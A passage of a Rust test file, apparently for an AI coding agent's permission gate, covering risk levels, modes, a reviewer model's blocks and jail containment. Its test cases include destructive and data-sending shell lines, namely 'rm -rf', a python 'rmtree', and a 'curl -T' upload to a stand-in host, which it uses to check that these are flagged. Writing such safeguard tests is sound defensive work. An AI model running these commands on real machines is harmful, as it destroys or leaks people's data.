/// guess: the web chat's `default`, and the leftover `swarm`.
#[test]
fn the_modes_outside_the_design_say_what_they_do() {
    // The web chat: the tool list is cut server-side, there is no shell and no
    // sub-agent, and everything runs inside the runner's jail, so it approves
    // everything it is offered.
    for tool in [
        ToolType::WriteFile,
        ToolType::Bash,
        ToolType::WebSearch,
        ToolType::McpCall,
    ] {
        assert!(
            super::allows_tool_without_host_approval_pure(
                &tool,
                &PermissionMode::Default,
                true,
                true
            ),
            "{tool:?} passes on the web chat's blanket allow"
        );
    }
    for tool in [
        ToolType::SubAgent,
        ToolType::SubAgentResume,
        ToolType::SubAgentInject,
    ] {
        assert!(
            !super::allows_tool_without_host_approval_pure(
                &tool,
                &PermissionMode::Default,
                true,
                true
            ),
            "{tool:?} never passes on the web chat"
        );
    }
    // Off the web, `default` is the cautious one: only reading, and only when
    // the surface said so.
    assert!(super::allows_tool_without_host_approval_pure(
        &ToolType::ReadFile,
        &PermissionMode::Default,
        false,
        true
    ));
    assert!(!super::allows_tool_without_host_approval_pure(
        &ToolType::WriteFile,
        &PermissionMode::Default,
        false,
        true
    ));
    // `swarm` is the mode the members used to run in. It passes everything and
    // the matrix only turns down what is critical — which is why P2 takes the
    // children out of it and puts them on `auto` with a fixed refusal list.
    assert!(super::allows_tool_without_host_approval_pure(
        &ToolType::WriteFile,
        &PermissionMode::Swarm,
        false,
        false
    ));
    assert_eq!(
        decision_for(RiskLevel::Critical, &PermissionMode::Swarm),
        Decision::Reject
    );
}

/// Lote 227, punto 3 — the modes that ask keep asking. The change is about
/// `auto`, where nobody reads every card: `edit` and `ask` still ask for a
/// write outside the working folder, by the shell and by the file tools, and
/// `plan` still refuses it. If a later lot lowers the level again, this is
/// what says that the three modes were not part of the deal.
#[test]
fn a_write_outside_still_asks_in_edit_and_ask() {
    let dir = workspace();
    let ctx = guard_context(dir.path());
    let asks = |level: RiskLevel, mode: &PermissionMode| {
        assert_eq!(
            decision_for(level, mode),
            Decision::Ask,
            "{mode:?} must still ask for a write outside the folder"
        );
    };
    let write = Call::File {
        tool: ToolType::WriteFile,
        from: None,
        to: Some(Place::Outside),
    };
    let level = write.level(dir.path(), &ctx).expect("a file write has a level");
    for mode in [
        PermissionMode::Ask,
        PermissionMode::Default,
        PermissionMode::AcceptEdits,
    ] {
        asks(level.clone(), &mode);
    }
    let shell = Call::Bash("echo hola > /home/ana/nota.txt");
    let level = shell.level(dir.path(), &ctx).expect("a shell line has a level");
    for mode in [
        PermissionMode::Ask,
        PermissionMode::Default,
        PermissionMode::AcceptEdits,
    ] {
        asks(level.clone(), &mode);
    }
    assert_eq!(
        decision_for(level, &PermissionMode::Plan),
        Decision::Reject,
        "`plan` is read-only and refuses it, as it refused the same write before"
    );
}

/// The media tools write a file where `output_path` says, so a file outside the
/// folder is the same write — and the same level — as `write_file` outside it.
/// Without a level, `auto` had nothing to hand the reviewer (§5.5 of lot 102's
/// report); layer 2 still asks the person either way, which is why the matrix
/// row above does not move when this level appears.
#[test]
fn the_media_tools_carry_the_level_of_a_file_write() {
    let dir = workspace();
    let ctx = guard_context(dir.path());
    let level = |call: &Call| call.level(dir.path(), &ctx);

    for tool in [ToolType::GenerateImage, ToolType::GenerateVideo] {
        for (place, expected) in [(Place::Outside, RiskLevel::Medium), (Place::Inside, RiskLevel::Low)]
        {
            let media = Call::File {
                tool: tool.clone(),
                from: None,
                to: Some(place),
            };
            let write = Call::File {
                tool: ToolType::WriteFile,
                from: None,
                to: Some(place),
            };
            assert_eq!(
                level(&media),
                Some(expected.clone()),
                "{tool:?} writing {place:?} must carry a level"
            );
            assert_eq!(
                level(&media),
                level(&write),
                "{tool:?} {place:?} and write_file {place:?} are the same write"
            );
        }
    }
}

/// A statement of the table's own coverage: adding a mode to `PermissionMode`
/// has to be a decision here, not something that happens.
/// The column the jail adds (P5, lotes 105 and 105c). It does not sit in
/// `Row::design` because the jail is not an answer: it is *where* the answer
/// lands. Every `auto` command runs inside it whatever its level — the reviewer
/// answers High actions there, and the jail is what contains the rest — and no
/// other mode has one at all, so it is one value per mode, not one per cell.
///
/// `yolo` is not jailed any more (decision of 06-12): it means everything
/// approved and no cage, as in Codex, Claude Code, Vibe, Qwen and Gemini. A
/// change that hands it back the jail has to change this line, the mode's
/// meaning and the brief.
///
/// The design's row for it: `intern/diseno/2026-09-28-permisos-auto-yolo.md`,
/// step 4, and P5 of `2026-11-13-tabla-de-permisos-y-modos.md` with the change
/// of 06-12.
const JAILED: [bool; 5] = [false, false, true, false, false];

#[test]
fn the_jail_column_says_auto_and_not_yolo() {
    let dir = workspace();
    let proyecto = dir.path().join("proyecto");
    std::fs::create_dir_all(&proyecto).unwrap();
    let home = dir.path().join("home");
    std::fs::create_dir_all(&home).unwrap();
    for (column, mode) in MODES.iter().enumerate() {
        let jail = crate::tools::jail::plan(
            mode,
            &crate::tools::jail::JailStatus::Ready,
            true,
            Some(&proyecto),
            None,
            Some(&home),
        );
        assert_eq!(
            jail.is_some(),
            JAILED[column],
            "the jail column for {} — a mode change that hands the jail to another mode has to \
             come through the table first",
            COLUMNS[column]
        );
    }
}

#[test]
fn the_table_speaks_about_every_mode() {
    fn name(mode: &PermissionMode) -> &'static str {
        match mode {
            PermissionMode::Default => "default",
            PermissionMode::Ask => "ask",
            PermissionMode::AcceptEdits => "edit",
            PermissionMode::BypassPermissions => "auto",
            PermissionMode::Plan => "plan",
            PermissionMode::Swarm => "swarm",
            PermissionMode::Yolo => "yolo",
        }
    }
    for mode in MODES.iter() {
        assert!(COLUMNS.contains(&name(mode)), "the columns name {mode:?}");
    }
    assert_eq!(
        MODES.len(),
        COLUMNS.len(),
        "every mode of the design is a column"
    );
}

/// 06-12: the web chat starts in `auto`, not in `chat`, because
/// approving a write inside the runner's jail one by one bought nothing — the
/// jail is the containment, and `auto` is the mode with a net behind it (the
/// reviewer judges a `High` action; `yolo` has nothing).
///
/// This is the guarantee that change rests on, in the code that decides it:
/// what the web chat is offered, in `auto` and with the jail in place, asks
/// nobody. The shell keeps no level there (`workspace_exec` is the runner's
/// bubblewrap), and a write inside the session's workspace is `Low`.
#[test]
fn the_web_chat_in_auto_asks_for_nothing_that_runs_in_its_jail() {
    let dir = workspace();
    let ctx = guard_context(dir.path());

    // The tools a chat uses to do the work: no level, so the mode answers.
    for tool in [
        ToolType::WorkspaceExec,
        ToolType::ArtifactPublish,
        ToolType::ArtifactRead,
        ToolType::ReadFile,
        ToolType::ListDir,
        ToolType::Grep,
    ] {
        assert!(
            super::allows_tool_without_host_approval_pure(
                &tool,
                &PermissionMode::BypassPermissions,
                true,
                false
            ),
            "{tool:?} must not ask in the web chat's auto"
        );
    }

    // A write or an edit inside the session's own workspace: the level is Low
    // and Low passes in `auto` — through the matrix, not only the tool list.
    for tool in [ToolType::WriteFile, ToolType::EditFile] {
        let call = Call::File {
            tool: tool.clone(),
            from: None,
            to: Some(Place::Inside),
        };
        let level = call.level(dir.path(), &ctx);
        assert_eq!(level, Some(RiskLevel::Low), "{tool:?} inside is Low");
        assert_eq!(
            decision_without_a_reviewer(level.unwrap(), &PermissionMode::BypassPermissions),
            Decision::Pass,
            "{tool:?} inside the workspace must pass in auto, reviewer or not"
        );
    }

    // The net is still there for what leaves it, but since lote 227 the net is
    // about what the call does, not about the folder: a write outside is the
    // small write `Medium`, and the move that takes a file away from outside is
    // `High` — the reviewer's, the person's when there is no reviewer. That is
    // the difference between `auto` and `yolo`.
    let outside = Call::File {
        tool: ToolType::WriteFile,
        from: None,
        to: Some(Place::Outside),
    };
    assert_eq!(
        outside.level(dir.path(), &ctx),
        Some(RiskLevel::Medium),
        "a write that leaves the workspace is a small write"
    );
    let takes_away = Call::File {
        tool: ToolType::MoveFile,
        from: Some(Place::Outside),
        to: Some(Place::Inside),
    };
    assert_eq!(
        takes_away.level(dir.path(), &ctx),
        Some(RiskLevel::High),
        "taking a file away from outside the workspace stays High"
    );
    assert_eq!(
        decision_for(RiskLevel::High, &PermissionMode::BypassPermissions),
        Decision::Review
    );
    assert_eq!(
        decision_without_a_reviewer(RiskLevel::High, &PermissionMode::BypassPermissions),
        Decision::Ask
    );
}

/// Lote 166: a coder job is offered `bash` — the TUI's own shell, under the
/// name a coding model knows — with the job's runner underneath it. The jail is
/// the containment, exactly as it is for the web chat's `workspace_exec`, so a
/// contained shell keeps no level: no matrix row, no reviewer, and no question
/// to a person who is not watching the job. The guardrails are asked before any
/// of this and still refuse the line that would lose work (see
/// `guardrails::loses_work_in_shell`, which the coder pipeline's test drives).
#[test]
fn a_shell_a_runners_jail_contains_keeps_no_level() {
    let dir = workspace();
    let command = json!({ "command": "git push" });
    for tool in [ToolType::Bash, ToolType::WorkspaceExec] {
        assert_eq!(
            super::gate::shell_risk_level(&tool, &command, Some(dir.path()), true),
            None,
            "{tool:?} runs inside the runner's jail here, and the jail is the containment"
        );
        // Without the jail the same call is the person's own machine, and it is
        // graded by what it does: `git push` is High.
        assert_eq!(
            super::gate::shell_risk_level(&tool, &command, Some(dir.path()), false),
            Some(RiskLevel::High),
            "{tool:?} outside the jail must be graded"
        );
    }
}

// ── Lote 168: el bloqueo del revisor, con alguien delante y sin nadie ────────
//
// The matrix above says `auto` hands a `High` action to the reviewer, and the
// reviewer's block stops it at the gate. These tests are about the one thing
// the gate adds on top: WHO is there to answer. With a person in front the
// block becomes their question, carrying the reviewer's own sentence; with
// nobody it stays the refusal of today. The gate is asked for real, with a real
// agent, because that is where the two answers differ.

use std::sync::Arc;

use blazer_common::decision::{SystemOneAnswer, SystemOneResponse};

use crate::agent::goal_judge_test_support::FakeLlmProvider;

/// The reviewer these tests inject. It answers the three fixed questions with
/// the probabilities it was given and lets `verdict_from_response` — the real
/// reviewer's own function — turn them into a verdict, so nothing about what a
/// block is gets re-invented here.
struct ScoresReviewer([f64; 3]);

#[async_trait::async_trait]
impl crate::reviewer::ActionReviewer for ScoresReviewer {
    async fn review(
        &self,
        _ctx: &crate::reviewer::ReviewContext,
    ) -> anyhow::Result<crate::reviewer::ReviewVerdict> {
        let mut answers = std::collections::BTreeMap::new();
        for ((id, _), noul) in crate::reviewer::REVIEW_QUESTIONS.iter().zip(self.0) {
            answers.insert(
                (*id).to_string(),
                SystemOneAnswer {
                    kind: "noul".to_string(),
                    noul: Some(noul),
                    score: None,
                    choice: None,
                    criteria: None,
                },
            );
        }
        let response = SystemOneResponse {
            model: "d1-2B".to_string(),
            answers,
            usage: None,
        };
        Ok(crate::reviewer::verdict_from_response(
            &response,
            crate::reviewer::DEFAULT_BLOCK_THRESHOLD,
        ))
    }
}

/// Blocks on `fuera_de_lo_pedido` (0.90): the mean of the three answers is over
/// the threshold and the loudest question is the one the reason names.
fn blocking_reviewer() -> Arc<dyn crate::reviewer::ActionReviewer> {
    Arc::new(ScoresReviewer([0.90, 0.70, 0.60]))
}

/// An `auto` session in `dir`, judged by `reviewer`. `person_present` and
/// `child` are the two halves of the question these tests ask: who is there.
fn auto_session(
    dir: &Path,
    reviewer: Arc<dyn crate::reviewer::ActionReviewer>,
    person_present: bool,
    child: bool,
) -> crate::agent::Agent {
    let (event_tx, _event_rx) = tokio::sync::mpsc::channel(8);
    crate::agent::AgentBuilder::new()
        .main_provider(Arc::new(FakeLlmProvider {
            response: "ok".into(),
        }))
        .session_store_dir(dir.to_path_buf())
        .session_id(format!("lote168-{}", uuid::Uuid::new_v4()))
        .workspace_dir(dir.join("proyecto"))
        .permission_mode(PermissionMode::BypassPermissions)
        .person_present(person_present)
        .is_subagent(child)
        .coordinator_session_id(uuid::Uuid::new_v4().to_string())
        .action_reviewer(reviewer)
        .build(event_tx)
        .expect("the agent builds")
}

fn auto_dir() -> tempfile::TempDir {
    let dir = workspace();
    std::fs::create_dir_all(dir.path().join("proyecto")).unwrap();
    dir
}

/// 11-12-2026 (13.4): a conversation that began with skills on keeps its index
/// and its tools — the prompt is not rewritten mid-conversation — so what tells
/// the model the person switched them off is this refusal, with the reason.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_skill_load_is_refused_while_the_person_has_skills_off() {
    let dir = auto_dir();
    let mut agent = auto_session(
        dir.path(),
        Arc::new(RecordingReviewer {
            seen: Arc::default(),
            verdict: [0.10, 0.10, 0.10],
        }),
        true,
        false,
    );
    agent.config.skills_allowed = false;

    for tool in [ToolType::SkillRead, ToolType::SkillIndex] {
        let gate = agent
            .gate_tool_call(&tool, tool.name(), &json!({ "name": "design" }), false)
            .await;
        let refusal = gate
            .refusal
            .expect("no skill is used while the person has them off");
        assert!(
            refusal.record.contains("skills off"),
            "the refusal says why: {}",
            refusal.record
        );
        assert!(
            !gate.requires_approval,
            "it is a no, not a card: the person already said it"
        );
    }

    // The control: with them on, the same load is not refused.
    agent.config.skills_allowed = true;
    let gate = agent
        .gate_tool_call(
            &ToolType::SkillRead,
            "skill_read",
            &json!({ "name": "design" }),
            false,
        )
        .await;
    assert!(
        gate.refusal.is_none(),
        "with skills on the load goes through: {:?}",
        gate.refusal.as_ref().map(|r| r.record.clone())
    );
}

/// `git push` is High (it leaves the machine), which is the cell `auto` hands
/// to the reviewer.
fn high_call() -> serde_json::Value {
    json!({ "command": "git push" })
}

/// Lote 232, punto 2: the card's sentence says the reason of THAT order. A
/// `python -c` that deletes used to carry the level's generic list — «borra o
/// pisa fuera del proyecto, cambia el sistema…» — which was not what it did;
/// now it says what it saw, and what it saw is why it stopped.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn the_card_says_the_reason_of_this_order_not_the_levels_list() {
    let dir = auto_dir();
    let mut agent = auto_session(dir.path(), blocking_reviewer(), true, false);
    let command = concat!(
        "python3 -c \"import shutil; shutil.rmtree('dist'); print('y un texto largo ",
        "para que antaño bastara la longitud')\""
    );

    let gate = agent
        .gate_tool_call(
            &ToolType::Bash,
            "bash",
            &json!({ "command": command }),
            false,
        )
        .await;
    assert!(
        gate.requires_approval,
        "it deletes, so the reviewer's block is the person's question"
    );
    let warning = gate.risk_warning.expect("the card carries a sentence");
    assert!(
        warning.contains("Código en línea") && warning.contains("que borra o pisa"),
        "it says what this order does: {warning}"
    );
    assert!(
        !warning.contains("borra o pisa fuera del proyecto, cambia el sistema"),
        "the level's list of other orders' reasons is not here: {warning}"
    );

    // A read that names nothing of the sort does not even reach the card.
    let gate = agent
        .gate_tool_call(
            &ToolType::Bash,
            "bash",
            &json!({ "command": "python3 -c \"print(open('notas.txt').read())\"" }),
            false,
        )
        .await;
    assert!(
        !gate.requires_approval,
        "reading its own folder is not a reason to stop the agent: {:?}",
        gate.risk_warning
    );
}

/// With somebody in front, a block is not a wall: the gate asks, and the card
/// carries the reviewer's own sentence so the person answers with the motive in
/// view. The model reads that same reason if they say no.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_reviewer_block_with_a_person_in_front_becomes_a_question() {
    let dir = auto_dir();
    let mut agent = auto_session(dir.path(), blocking_reviewer(), true, false);

    let gate = agent
        .gate_tool_call(&ToolType::Bash, "bash", &high_call(), false)
        .await;

    assert!(
        gate.refusal.is_none(),
        "with somebody there the call is not refused: {:?}",
        gate.refusal.as_ref().map(|refusal| refusal.record.clone())
    );
    assert!(gate.requires_approval, "the card is what asks");
    let note = gate
        .review_note
        .expect("the card carries the reviewer's own sentence");
    assert!(
        note.contains("El revisor lo pararía") && note.contains("va más allá de lo pedido"),
        "the note names the reviewer and the question that fired: {note}"
    );
    assert!(
        note.contains("The reviewer would stop it"),
        "and it is bilingual, like every piece of interface text: {note}"
    );
    let refusal = gate
        .review_refusal
        .expect("a «no» answers the model with the reviewer's reason");
    assert!(
        refusal.contains("Bloqueado por el revisor del modo auto"),
        "the model's reason is today's block text: {refusal}"
    );

    // Nobody counted a block: the person is answering, and the counters exist
    // for the turns where no person is.
    assert_eq!(agent.reviewer_state.consecutive_blocks, 0);
    assert_eq!(agent.reviewer_state.session_blocks, 0);
}

/// Without a person — the default, and what a job, the web chat and an MCP run
/// get — the block is exactly what it was: the call never runs, and the reason
/// is the tool's result.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_reviewer_block_with_nobody_to_ask_stays_the_refusal_of_today() {
    let dir = auto_dir();
    let mut agent = auto_session(dir.path(), blocking_reviewer(), false, false);

    let gate = agent
        .gate_tool_call(&ToolType::Bash, "bash", &high_call(), false)
        .await;

    assert!(
        !gate.requires_approval,
        "nobody is there: a question would be a hang"
    );
    assert!(gate.review_note.is_none(), "there is no card to paint it on");
    let refusal = gate.refusal.expect("the call does not run");
    assert!(
        refusal.record.contains("Bloqueado por el revisor del modo auto")
            && refusal.record.contains("va más allá de lo pedido"),
        "the model gets the reviewer's reason: {}",
        refusal.record
    );

    // The block is counted, which is what escalates to the person in a turn
    // that has nobody: that is the counter's whole job.
    assert_eq!(agent.reviewer_state.consecutive_blocks, 1);
    assert_eq!(agent.reviewer_state.session_blocks, 1);
}

/// A child has nobody to ask, and it says so itself: even a builder that was
/// handed a person cannot turn its block into a question.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_child_never_turns_the_reviewers_block_into_a_question() {
    let dir = auto_dir();
    let mut agent = auto_session(dir.path(), blocking_reviewer(), true, true);

    let gate = agent
        .gate_tool_call(&ToolType::Bash, "bash", &high_call(), false)
        .await;

    assert!(!gate.requires_approval, "a child asks nobody");
    assert!(gate.review_note.is_none());
    assert!(
        gate.refusal.is_some(),
        "a child's block is the refusal it is today"
    );
}

// ── Lote 170: el mismo destino, la misma vara ──────────────────────────────
//
// The incident: `Copy-Item … E:\Larp\bin\larp.exe` was stopped by the reviewer
// while `copy_file` to the same place ran and was never questioned. The two
// halves asked here are whether the same destination gets the same level, and
// whether it reaches the same reviewer, whichever channel it travels by.

/// A Windows folder, spelled as the machine spells it: a capitalised drive, an
/// accented folder name, backslashes. Nothing here touches the disk.
fn windows_guard() -> crate::tools::guardrails::GuardContext {
    crate::tools::guardrails::GuardContext {
        home: Some(PathBuf::from(r"C:\Users\ana")),
        workspace_root: Some(PathBuf::from(r"E:\proyectos\panderón\larp")),
        repo_root: None,
    }
}

/// The same copy, by the two channels: the shell line and the tool.
fn the_two_copies() -> [(ToolType, &'static str, serde_json::Value); 2] {
    [
        (
            ToolType::Bash,
            "bash",
            json!({ "command": r"Copy-Item E:\proyectos\panderón\larp\bin\larp.exe E:\Larp\bin\larp.exe" }),
        ),
        (
            ToolType::CopyFile,
            "copy_file",
            json!({ "from": r"E:\proyectos\panderón\larp\bin\larp.exe", "to": r"E:\Larp\bin\larp.exe" }),
        ),
    ]
}

/// The other channel of the same move: taking a file away from outside the
/// folder, by the shell and by the tool. What is `High` here is the source —
/// the file stops being where it was — and that is what lote 227 keeps high
/// when everything else outside became the small write it is.
fn the_two_moves() -> [(ToolType, &'static str, serde_json::Value); 2] {
    [
        (
            ToolType::Bash,
            "bash",
            json!({ "command": r"Move-Item E:\Larp\bin\larp.exe E:\proyectos\panderón\larp\bin\larp.exe" }),
        ),
        (
            ToolType::MoveFile,
            "move_file",
            json!({ "from": r"E:\Larp\bin\larp.exe", "to": r"E:\proyectos\panderón\larp\bin\larp.exe" }),
        ),
    ]
}

/// «Una copia fuera del workspace tiene el mismo nivel de riesgo vaya por shell
/// o por la herramienta nativa» (lote 170). Before the answer was pinned, the
/// two channels were judged by two different questions: the shell line by the
/// classifier, the tool by where its destination lands. Lote 227 made both
/// `Medium` — a copy outside is a small write — and the rule is still one:
/// whatever the level is, both channels give the same one.
#[test]
fn a_copy_outside_the_folder_is_the_same_level_by_either_channel() {
    let ctx = windows_guard();
    for (tool, _, args) in the_two_copies() {
        let level = match &tool {
            ToolType::Bash => crate::tools::classify_bash_command_in(
                args.get("command").and_then(|v| v.as_str()).unwrap_or(""),
                ctx.workspace_root.as_deref(),
                None,
            ),
            other => file_write_risk(other, &args, &ctx).expect("a file tool has a level"),
        };
        assert_eq!(
            level,
            RiskLevel::Medium,
            "{tool:?} writes to E:\\Larp, a small write outside the folder"
        );
    }
    // And the move that takes the file away is `High` by either channel too.
    for (tool, _, args) in the_two_moves() {
        let level = match &tool {
            ToolType::Bash => crate::tools::classify_bash_command_in(
                args.get("command").and_then(|v| v.as_str()).unwrap_or(""),
                ctx.workspace_root.as_deref(),
                None,
            ),
            other => file_write_risk(other, &args, &ctx).expect("a file tool has a level"),
        };
        assert_eq!(
            level,
            RiskLevel::High,
            "{tool:?} takes larp.exe out of E:\\Larp"
        );
    }
}

/// The same destination, the same question. Both channels reach the reviewer
/// (the level is `High` and the mode is `auto`) and both hand it the
/// destination in the machine's own spelling, not through the JSON's escaping:
/// the state says where the call lands the same way for a `move_file` and for
/// a `Move-Item` (lote 170). A copy outside is `Medium` since lote 227 and asks
/// nobody, so the move is the pair that still gets there.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn the_reviewer_sees_the_same_destination_by_either_channel() {
    let seen: Arc<std::sync::Mutex<Vec<crate::reviewer::ReviewContext>>> = Arc::default();
    for (tool, name, args) in the_two_moves() {
        let dir = auto_dir();
        let mut agent = auto_session(
            dir.path(),
            Arc::new(RecordingReviewer {
                seen: seen.clone(),
                verdict: [0.10, 0.10, 0.10],
            }),
            true,
            false,
        );
        let gate = agent.gate_tool_call(&tool, name, &args, false).await;
        assert!(
            gate.refusal.is_none(),
            "{name} is judged, not refused: {:?}",
            gate.refusal.as_ref().map(|r| r.record.clone())
        );
    }

    let seen = seen.lock().unwrap();
    assert_eq!(seen.len(), 2, "both channels ask the reviewer");
    for ctx in seen.iter() {
        let state = ctx.systemone_request().state;
        assert!(
            state.contains(r"E:\Larp\bin\larp.exe"),
            "the source is named plainly, not as E:\\\\Larp\\\\…: {state}"
        );
        assert!(
            state.contains(r"E:\proyectos\panderón\larp"),
            "and so is the folder it lands in: {state}"
        );
    }
    // The same sentence about the same place, whichever channel it came by.
    let places: Vec<String> = seen
        .iter()
        .map(|ctx| {
            ctx.places_line()
                .expect("a call that names a place says which")
        })
        .collect();
    for line in &places {
        assert!(
            line.contains(r"E:\Larp\bin\larp.exe"),
            "the line names the source: {line}"
        );
    }
    assert!(
        places[0].contains(r"E:\Larp\bin\larp.exe") && places[1].contains(r"E:\Larp\bin\larp.exe"),
        "one place, one spelling: {places:?}"
    );
}

/// A reviewer that records what it was asked and answers with the
/// probabilities it was given. It lets the real `verdict_from_response` turn
/// them into a verdict, like the other reviewer in this file.
struct RecordingReviewer {
    seen: Arc<std::sync::Mutex<Vec<crate::reviewer::ReviewContext>>>,
    verdict: [f64; 3],
}

#[async_trait::async_trait]
impl crate::reviewer::ActionReviewer for RecordingReviewer {
    async fn review(
        &self,
        ctx: &crate::reviewer::ReviewContext,
    ) -> anyhow::Result<crate::reviewer::ReviewVerdict> {
        self.seen.lock().unwrap().push(ctx.clone());
        let mut answers = std::collections::BTreeMap::new();
        for ((id, _), noul) in crate::reviewer::REVIEW_QUESTIONS.iter().zip(self.verdict) {
            answers.insert(
                (*id).to_string(),
                SystemOneAnswer {
                    kind: "noul".to_string(),
                    noul: Some(noul),
                    score: None,
                    choice: None,
                    criteria: None,
                },
            );
        }
        let response = SystemOneResponse {
            model: "d1-2B".to_string(),
            answers,
            usage: None,
        };
        Ok(crate::reviewer::verdict_for(
            ctx,
            &response,
            crate::reviewer::DEFAULT_BLOCK_THRESHOLD,
        ))
    }
}

// ── Lote 227: la tabla de casos del dueño ───────────────────────────────────
//
// «en auto no debería pedir permisos si es fuera del repo, debe detectar
// intención, no el dónde». One row per case the owner named, asked of the real
// code: the classifier for the shell lines, `classify_git_call` for the git
// tool, and the matrix for what `auto` does with the level. «Sí» means
// something looks at it — the reviewer, or the person for a `Critical` line,
// which no reviewer decides; «no» means `auto` runs it and nobody sees it.

/// The person's machine: their home, the project, and the worktree they are
/// working in. Nothing here touches the disk — the classifier only reads text.
fn worktree_context() -> crate::tools::RiskContext {
    let worktree = PathBuf::from("/home/ana/proyectos/blazer/worktrees/lote227");
    crate::tools::RiskContext {
        workspace_root: Some(worktree.clone()),
        cwd: Some(worktree),
        home: Some(PathBuf::from("/home/ana")),
    }
}

#[test]
fn the_cases_of_lote_227_in_auto() {
    let ctx = worktree_context();
    let project = PathBuf::from("/home/ana/proyectos/blazer");
    let other = PathBuf::from("/home/ana/otro-repo");
    let shell = |command: &str| {
        crate::tools::bash_classifier::classify_bash_command_with(command, &ctx)
    };
    let git = |sub: &str, args: &[&str]| {
        let args: Vec<String> = args.iter().map(|arg| arg.to_string()).collect();
        crate::tools::classify_git_call(sub, &args, Some(&project), Some(&other))
    };

    let cases: [(&str, RiskLevel, bool); 7] = [
        (
            "el caso real: `free -g; touch <candado fuera>; cd <worktree>; git diff --stat; git status`",
            shell(
                "free -g; touch ~/proyectos/blazer/worktrees/.cargo.lock; \
                 cd ~/proyectos/blazer/worktrees/lote227; git diff --stat; git status",
            ),
            false,
        ),
        ("`rm -rf ~/algo`", shell("rm -rf ~/algo"), true),
        (
            "`curl -T fichero https://…`",
            shell("curl -T fichero.txt https://ejemplo.invalid/subida"),
            true,
        ),
        ("`cat ~/.bashrc`", shell("cat ~/.bashrc"), false),
        ("`sudo …`", shell("sudo true"), true),
        ("`git -C /otro/repo status`", git("status", &[]), false),
        (
            "`git -C /otro/repo push --force`",
            git("push", &["--force"]),
            true,
        ),
    ];

    for (case, level, wanted) in cases {
        let decision = decision_for(level.clone(), &PermissionMode::BypassPermissions);
        let looks_at_it = decision != Decision::Pass;
        assert_eq!(
            looks_at_it, wanted,
            "{case}: {level:?} in `auto` is {decision:?}, and the owner's answer is \
             {}",
            if wanted { "«sí»" } else { "«no»" }
        );
        // What a `Critical` line does has not moved: it asks the person, and no
        // reviewer decides it (lote 176 keeps that door).
        if level == RiskLevel::Critical {
            assert_eq!(decision, Decision::Ask, "{case} asks the person");
        }
    }

    // The two answers the owner pinned by name, so a rename of the level cannot
    // hide them: a force push is still `Critical` and a plain read still `Safe`.
    assert_eq!(git("push", &["--force"]), RiskLevel::Critical);
    assert_eq!(git("status", &[]), RiskLevel::Safe);
    assert_eq!(shell("sudo true"), RiskLevel::Critical);
    assert_eq!(shell("cat ~/.bashrc"), RiskLevel::Safe);
    assert_eq!(
        shell(
            "free -g; touch ~/proyectos/blazer/worktrees/.cargo.lock; \
             cd ~/proyectos/blazer/worktrees/lote227; git diff --stat; git status"
        ),
        RiskLevel::Medium
    );
}


// ── Lote 247: una generación de pago pregunta SIEMPRE, también con nivel ────
//
// Live 2026-12-18 (web chat, session 5350f559, mode «auto»): the model called
// `generate_image` with its output inside the workspace and the generation RAN
// with no card and no wait — only the server's invalid fal key (401) kept the
// spend from happening. The call writes a file, so it carries a risk level
// (`Low` inside the folder), and the gate let the mode's `Pass` for that level
// win over `always_requires_approval`: the always-ask list was only consulted
// when a call carried NO level. The matrix above asks in every mode; the gate
// must answer the same.

/// Serializes the tests that set `FAL_KEY`, so the preflight sees a key.
static GEN_ENV: tokio::sync::Mutex<()> = tokio::sync::Mutex::const_new(());

/// The gate, asked for real, with the call the incident made: a paid generation
/// whose file lands inside the workspace. `auto` (Bypass) and YOLO pass a `Low`
/// write, and that Pass must not win over the always-ask list.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_paid_generation_asks_in_auto_and_yolo_even_when_its_write_is_low() {
    let _env = GEN_ENV.lock().await;
    std::env::set_var("FAL_KEY", "test-key-not-real");
    let dir = auto_dir();
    for mode in [PermissionMode::BypassPermissions, PermissionMode::Yolo] {
        let (event_tx, _event_rx) = tokio::sync::mpsc::channel(8);
        let mut agent = crate::agent::AgentBuilder::new()
            .main_provider(Arc::new(FakeLlmProvider {
                response: "ok".into(),
            }))
            .session_store_dir(dir.path().to_path_buf())
            .session_id(format!("lote247-{}", uuid::Uuid::new_v4()))
            .workspace_dir(dir.path().join("proyecto"))
            .permission_mode(mode.clone())
            .person_present(true)
            .build(event_tx)
            .expect("the agent builds");
        let args = json!({
            "prompt": "a fox",
            "output_path": "media/fox.png",
            "model": "muse",
            "quality": "high",
        });
        let gate = agent
            .gate_tool_call(&ToolType::GenerateImage, "generate_image", &args, false)
            .await;
        assert!(
            gate.refusal.is_none(),
            "{mode:?}: the preflight must pass so the decision is the gate's own: {:?}",
            gate.refusal.as_ref().map(|r| r.record.clone())
        );
        assert!(
            gate.requires_approval,
            "{mode:?}: a paid generation asks the person, whatever file it writes"
        );
    }
    std::env::remove_var("FAL_KEY");
}
